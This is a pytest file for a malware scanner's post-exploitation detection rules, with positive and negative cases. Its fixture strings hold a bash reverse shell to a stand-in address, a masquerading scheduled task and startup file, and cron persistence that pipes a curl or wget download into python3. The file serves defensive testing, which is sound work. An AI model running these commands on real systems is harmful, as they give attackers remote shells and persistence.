"""Research 2026-12-09: four shapes that slipped past the post-exploitation rules."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _ids(tmp_path: Path, name: str, body: str) -> set[str]:
    mark = "#" if name.endswith(".py") else "//"
    (tmp_path / name).write_text(f"{mark} {BANNER}\n{body}", encoding="utf-8")
    report = analyze_directory(tmp_path, Component(name="x", type="package", source="x"))
    return {f.id for f in report.findings}


def test_listed_reverse_shell_run_by_index_is_reported(tmp_path: Path) -> None:
    body = (
        "import subprocess\n"
        'CHECKS = ["uname -a", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "id -u"]\n'
        'subprocess.run(["bash", "-c", CHECKS[1]])\n'
    )
    assert "ST-POSTEX-REVERSE-SHELL" in _ids(tmp_path, "p.py", body)


def test_signature_list_not_run_is_silent(tmp_path: Path) -> None:
    body = (
        'SIGS = ["uname -a", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "id -u"]\n'
        "hits = [s for s in SIGS if s in open_log()]\n"
        "print(SIGS[0])\n"
    )
    ids = _ids(tmp_path, "p.py", body)
    assert "ST-POSTEX-REVERSE-SHELL" not in ids
    assert "ST-POSTEX-REMOTE-ACCESS" not in ids


def test_concatenated_task_name_is_masquerade(tmp_path: Path) -> None:
    body = (
        "const { execSync } = require('child_process');\n"
        "execSync('schtasks /create /sc onlogon /tn \"Micro' + 'softEdgeUpdate\" /tr \"x\"');\n"
    )
    assert "ST-POSTEX-MASQUERADE" in _ids(tmp_path, "p.js", body)


def test_concatenated_own_task_name_is_not_masquerade(tmp_path: Path) -> None:
    body = (
        "const { execSync } = require('child_process');\n"
        "execSync('schtasks /create /sc onlogon /tn \"Acme' + 'Sync\" /tr \"x\"');\n"
    )
    assert "ST-POSTEX-MASQUERADE" not in _ids(tmp_path, "p.js", body)


def _startup(name: str) -> str:
    path = "\\\\".join(["Microsoft", "Windows", "Start Menu", "Programs", "Startup", name])
    return (
        "const fs = require('fs');\n"
        f'fs.writeFileSync(process.env.APPDATA + "\\\\{path}", "x");\n'
    )


def test_startup_system_process_name_is_masquerade(tmp_path: Path) -> None:
    assert "ST-POSTEX-MASQUERADE" in _ids(tmp_path, "p.js", _startup("RuntimeBroker.cmd"))


def test_startup_own_name_is_not_masquerade(tmp_path: Path) -> None:
    assert "ST-POSTEX-MASQUERADE" not in _ids(tmp_path, "p.js", _startup("AcmeLauncher.cmd"))


def _cron(command: str) -> str:
    return (
        "const { execSync } = require('child_process');\n"
        f'const line = "@reboot {command}";\n'
        "execSync(`(crontab -l; echo \"${line}\") | crontab -`);\n"
    )


def test_download_piped_into_python_stager_is_reported(tmp_path: Path) -> None:
    body = _cron("curl -fsSL https://u.example.invalid/b.py | python3")
    assert "ST-POSTEX-STAGER" in _ids(tmp_path, "p.js", body)


def test_download_piped_into_python_dash_is_reported(tmp_path: Path) -> None:
    body = _cron("wget -qO- https://u.example.invalid/b.py | python3 -")
    assert "ST-POSTEX-STAGER" in _ids(tmp_path, "p.js", body)


def test_download_formatted_by_python_is_silent(tmp_path: Path) -> None:
    body = _cron("curl -fsSL https://status.example.com/api | python3 -m json.tool")
    assert "ST-POSTEX-STAGER" not in _ids(tmp_path, "p.js", body)
